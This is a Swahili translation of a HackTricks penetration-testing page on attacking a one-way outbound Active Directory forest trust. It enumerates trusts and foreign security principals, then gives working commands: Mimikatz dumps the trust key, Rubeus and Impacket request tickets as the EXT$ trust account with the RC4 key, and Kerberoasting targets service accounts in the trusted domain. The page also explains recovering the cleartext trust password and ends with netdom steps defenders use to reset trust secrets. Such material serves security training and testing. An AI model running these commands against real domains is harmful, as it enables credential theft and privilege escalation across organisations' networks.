# <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Kikoa cha Msitu wa Nje - Njia Moja (Inayotoka)

{{#include ../../banners/hacktricks-training.md}}

Katika hali hii, **kikoa chako** kinaweka **uaminifu** kwa baadhi ya **ruhusa** za wakuu kutoka **kikoa/msitu tofauti**.

## <span class="translation-source-anchor" id="enumeration"></span>Uchunguzi

### <span class="translation-source-anchor" id="outbound-trust"></span>Uaminifu Unaotoka

```bash
# Notice Outbound trust
Get-DomainTrust
SourceName      : root.local
TargetName      : ext.local
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM

# Lets find the current domain group giving permissions to the external domain
Get-DomainForeignGroupMember
GroupDomain             : root.local
GroupName               : External Users
GroupDistinguishedName  : CN=External Users,CN=Users,DC=DOMAIN,DC=LOCAL
MemberDomain            : root.io
MemberName              : S-1-5-21-1028541967-2937615241-1935644758-1115
MemberDistinguishedName : CN=S-1-5-21-1028541967-2937615241-1935644758-1115,CN=ForeignSecurityPrincipals,DC=DOMAIN,DC=LOCAL
## Note how the members aren't from the current domain (ConvertFrom-SID won't work)
```

Ikiwa una moduli ya AD, kagua pia **Trusted Domain Object (TDO)** moja kwa moja. Hii hukupa data ghafi ya uaminifu inayotegemea LDAP utakayohitaji baadaye unapoamua kama njia rahisi ni **matumizi mabaya ya FSP/kikundi** au **matumizi mabaya ya akaunti ya uaminifu**:

```powershell
# Enumerate the TDO created for the foreign forest/domain
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -SearchBase "CN=System,$((Get-ADDomain).DistinguishedName)" -Properties trustDirection,trustType,trustAttributes,flatName,securityIdentifier,whenCreated,whenChanged |
  Select Name,flatName,trustDirection,trustType,trustAttributes,securityIdentifier,whenCreated,whenChanged

# Fast trust hygiene check from the outbound side
Get-ADTrust -Identity ext.local -Properties ForestTransitive,SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation
```

Unapaswa pia kuorodhesha mahali ambapo wakuu wa kigeni kutoka `CN=ForeignSecurityPrincipals` walipewa ufikiaji. Mifano ya kawaida yenye manufaa ni:

- **Wasimamizi wa ndani** kwenye seva/DC katika kikoa chako cha sasa
- Uanachama katika **kikundi maalum cha kikoa** chenye ACL za watumiaji/kompyuta/GPO
- Haki za kurekebisha **vipengee vya kompyuta**, ambazo baadaye zinaweza kuwa [RBCD](resource-based-constrained-delegation.md) ikiwa usanidi wa uaminifu unaruhusu

## <span class="translation-source-anchor" id="trust-account-attack"></span>Shambulio la Akaunti ya Uaminifu

Wakati uaminifu wa upande mmoja unapoundwa kutoka kikoa/msitu **B** kwenda kikoa/msitu **A** (**B inaiamini A**), **akaunti ya uaminifu** ya **B** huundwa ndani ya **A**. Kwa mtazamo wa uaminifu unaotoka wa **A**, hili ni muhimu kwa sababu ukija kuhujumu **B** (upande unaoamini), unaweza kutoa siri ya uaminifu hapo na kuthibitisha utambulisho tena kwa **A** kama `B$`.<sup>[[1]](#references)</sup>

Jambo muhimu la kuelewa hapa ni kwamba nenosiri na taarifa za Kerberos za akaunti hiyo ya uaminifu zinaweza kutolewa kutoka kwa Kidhibiti Kikoa katika kikoa **kinachoamini** kwa kutumia:<sup>[[1]](#references)</sup>

```bash
Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.my.domain.local
```

Hili hufanya kazi kwa sababu akaunti ya uaminifu iliyoundwa katika kikoa **kinachoaminiwa** ni mkuu aliyewezeshwa ambaye huishia kupata haki za msingi za mtumiaji wa kawaida wa kikoa humo. Hilo mara nyingi linatosha kuanza kuorodhesha LDAP, kuomba tiketi na kupata njia inayofuata ya kupandisha mamlaka.<sup>[[1]](#references)</sup>

Katika hali ambapo `ext.local` ni kikoa **kinachoamini** na `root.local` ni kikoa **kinachoaminiwa** , akaunti ya mtumiaji inayoitwa `EXT$` huundwa ndani ya `root.local`. Kutoa funguo za uaminifu kutoka `ext.local` hufichua vitambulisho vinavyoweza kutumiwa kama `root.local\EXT$` dhidi ya `root.local`:<sup>[[1]](#references)</sup>

```bash
lsadump::trust /patch
```

Baada ya hapo, tumia ufunguo wa **RC4** uliotolewa ili kuthibitisha utambulisho kama `root.local\EXT$` ndani ya `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /user:EXT$ /domain:root.local /rc4:<RC4> /dc:dc.root.local /ptt
```

Kisha orodhesha kikoa kinachoaminiwa kama mkuu huyo, kwa mfano kwa kutumia Kerberoasting kwenye SPN yenye thamani kubwa katika `root.local`:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe kerberoast /user:svc_sql /domain:root.local /dc:dc.root.local
```

### <span class="translation-source-anchor" id="from-linux"></span>Kutoka Linux

Ikiwa umepata ufunguo wa akaunti ya uaminifu wa **RC4** , wazo hilo hilo hufanya kazi kutoka Linux kwa kutumia Impacket:

```bash
python getTGT.py -dc-ip dc.root.local root.local/EXT\$ -hashes :<RC4>
export KRB5CCNAME=EXT\$.ccache

# Kerberoast from the trusted domain as the trust account
GetUserSPNs.py -request -k -no-pass -dc-ip dc.root.local root.local/EXT\$ -outputfile root_spns.kerberoast

# Or reduce noise and request only one user
GetUserSPNs.py -request-user svc_sql -k -no-pass -dc-ip dc.root.local root.local/EXT\$
```

Ikiwa **RC4** haikubaliki, tumia badala yake **nenosiri la maandishi wazi** ulilopata (au funguo za **AES** zilizotokana nalo) na utumie tena taratibu za kawaida za [Over-Pass-the-Hash / Pass-the-Key](over-pass-the-hash-pass-the-key.md) na [Kerberoast](kerberoast.md) kutoka kwenye sehemu hiyo ya kuanzia.

### <span class="translation-source-anchor" id="key-material-gotchas"></span>Mambo ya kuzingatia kuhusu nyenzo za funguo

Usichanganye **funguo za uaminifu** na **vitambulisho vya akaunti ya uaminifu**:<sup>[[1]](#references)</sup>

- Katika uaminifu wa upande mmoja, pande zote mbili huhifadhi **TDO**, lakini **akaunti halisi ya mtumiaji ya `EXT$` ipo tu katika kikoa kinachoaminiwa**.
- Nenosiri la sasa la akaunti ya uaminifu huakisiwa katika siri ya uaminifu ya TDO (`NewPassword` / ufunguo wa sasa wa uaminifu).
- Ufunguo wa uaminifu wa **RC4** ndio kifaa cha ushahidi rahisi zaidi kutumia tena kwa `asktgt` kama akaunti ya uaminifu; katika usanidi chaguomsingi, kwa kawaida huu ndio aina ya usimbaji fiche inayofanya kazi, kwa sababu mara nyingi akaunti ya uaminifu huwa na `msDS-SupportedEncryptionTypes` tupu.
- Ikiwa unafikiria kutumia **funguo za uaminifu za AES**, kumbuka kwamba haziwezi kutumika badala ya funguo za AES za akaunti ya uaminifu kwa sababu chumvi hutofautiana.

Kwa hiyo, kwa mbinu iliyoelezwa kwenye ukurasa huu, pendelea kutumia aidha nyenzo ya **RC4** iliyotupwa au nenosiri la **maandishi wazi** lililorejeshwa.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="gathering-cleartext-trust-password"></span>Kupata nenosiri la uaminifu katika maandishi wazi

Katika mtiririko uliotangulia, hashi ya uaminifu ilitumika badala ya **nenosiri la maandishi wazi** (ambalo pia **hutupwa na mimikatz**).<sup>[[1]](#references)</sup>

Nenosiri la maandishi wazi linaweza kupatikana kwa kubadilisha matokeo ya \[ CLEAR ] kutoka mimikatz kutoka mfumo wa heksadesimali na kuondoa baiti tupu `\x00`:<sup>[[1]](#references)</sup>

![Shambulio la Akaunti ya Uaminifu - Kupata nenosiri la uaminifu katika maandishi wazi: Nenosiri la maandishi wazi linaweza kupatikana kwa kubadilisha matokeo ya ( CLEAR ) kutoka mimikatz kutoka mfumo wa heksadesimali na kuondoa baiti tupu...](<../../images/image (938).png>)

Wakati mwingine, wakati wa kuunda uhusiano wa uaminifu, mtumiaji lazima aandike nenosiri la uaminifu. Katika onyesho hili, ufunguo ni nenosiri asilia la uaminifu na kwa hiyo linaweza kusomeka na binadamu. Ufunguo unapozungushwa (chaguomsingi: kila siku 30), maandishi wazi kwa kawaida hayawezi tena kusomeka na binadamu, lakini bado yanaweza kutumika kitaalamu.<sup>[[1]](#references)</sup>

Nenosiri la maandishi wazi linaweza kutumiwa kufanya uthibitishaji wa kawaida kama akaunti ya uaminifu, badala ya kuomba TGT kwa kutumia ufunguo wa siri wa Kerberos wa akaunti ya uaminifu. Hapa, tunauliza `root.local` kutoka `ext.local` kuhusu wanachama wa `Domain Admins`:<sup>[[1]](#references)</sup>

![Shambulio la Akaunti ya Uaminifu - Kupata nenosiri la uaminifu katika maandishi wazi: Nenosiri la maandishi wazi linaweza kutumiwa kufanya uthibitishaji wa kawaida kama akaunti ya uaminifu, badala ya kuomba TGT...](<../../images/image (792).png>)

### <span class="translation-source-anchor" id="practical-limitations"></span>Vikwazo vya kiutendaji

> [!WARNING]
> Akaunti za uaminifu ni akaunti zisizo za kawaida. Kuingia kwa njia shirikishi kama vile **RUNAS / console / RDP** si njia inayotarajiwa hapa, na majaribio ya uthibitishaji wa **NTLM** yanaweza kushindwa kwa hitilafu ya `STATUS_NOLOGON_INTERDOMAIN_TRUST_ACCOUNT`. Panga kutumia **kuingia kwenye mtandao kwa Kerberos** (`asktgt`, LDAP, CIFS, Kerberoast) badala yake.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="persistence--cleanup-note"></span>Dokezo kuhusu kudumisha ufikiaji / usafishaji

Ikiwa watetezi watagundua kuwa kikoa kinachoamini kimevamiwa, wanapaswa kuzungusha siri ya uaminifu katika **pande zote mbili** kwa kutumia `netdom trust ... /resetOneSide ...`. Kwa mtazamo wa mhusika wa operesheni, hili ni muhimu kwa sababu **kurejesha upya kwa mikono hubatilisha mara moja nyenzo za zamani za uaminifu**, ilhali mzunguko wa kawaida wa nenosiri la uaminifu huhifadhi thamani za sasa/zilizotangulia wakati wa mabadiliko.<sup>[[2]](#references)</sup>

```bash
# Run once from the trusted side
netdom trust root.local /domain:ext.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*

# Run once from the trusting side
netdom trust ext.local /domain:root.local /resetOneSide /passwordT:<NEWPASS> /userO:administrator /passwordO:*
```

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Kichujio cha SID kama mpaka wa usalama kati ya vikoa? (Sehemu ya 7) – Shambulio la akaunti ya uaminifu – kutoka kikoa kinachoamini hadi kinachoaminiwa](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-7)
- [2] [Kurejesha Msitu wa AD – Kuweka upya nenosiri la uaminifu](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/forest-recovery-guide/ad-forest-recovery-reset-trust)

{{#include ../../banners/hacktricks-training.md}}
